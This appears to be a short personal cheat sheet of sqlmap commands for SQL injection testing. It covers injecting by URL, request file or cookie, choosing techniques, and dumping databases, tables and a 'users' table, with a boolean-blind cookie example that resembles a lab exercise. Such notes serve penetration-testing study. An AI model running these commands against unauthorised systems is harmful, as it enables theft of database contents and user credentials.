---
tags:
  - database
  - security
  - web
---
```
sqlmap -u "<URL>" -p "<INJECT_PARAM>" --user-agent=SQLMAP --random-agent --threads=10 --risk=3 --level=5 --dbms="<KNOWN_DB_TECH>" --os="<OS>" --technique="UB" --batch
```
# SQLMap From Request
```
sqlmap -r demorequest.txt -p "<inject_param>" --level=3 --dump --proxy=http://127.0.0.1:8080 --force-ssl
```
# SQLMap From Curl
- [[SQLMap From Curl Guide]]
# Batch
`--batch` will run in non-interactive mode, accepting all sqlmap defaults
# Techniques
- `U` : Union attacks
- `B` : Blind attacks
- `E` : Error attacks
- `S` : Stacked queries
- `T` : Timing attacks
- `Q` : Inline queries
# Dump All Databases
```
--dbs
```
![[SQLMap-20261206071043629.webp]]
# Dump Tables of Database
```
-D public --tables
```
![[SQLMap-20261206071117703.webp]]
# Dump Values in Table
```
-D public -T users --dump
```
![[SQLMap-20261206071147580.webp]]
# Examples
### SQLMap Inject Parameter
### SQLMap Inject Cookie SQLI Boolean Based Blind
```
sqlmap -u "https://" --cookie="TrackingId=Fs2BsMws*; session=12345" --level=2 --technique=B --string="Welcome back"
```
- `*` is the injection point
- `--string="Welcome back"` is the boolean true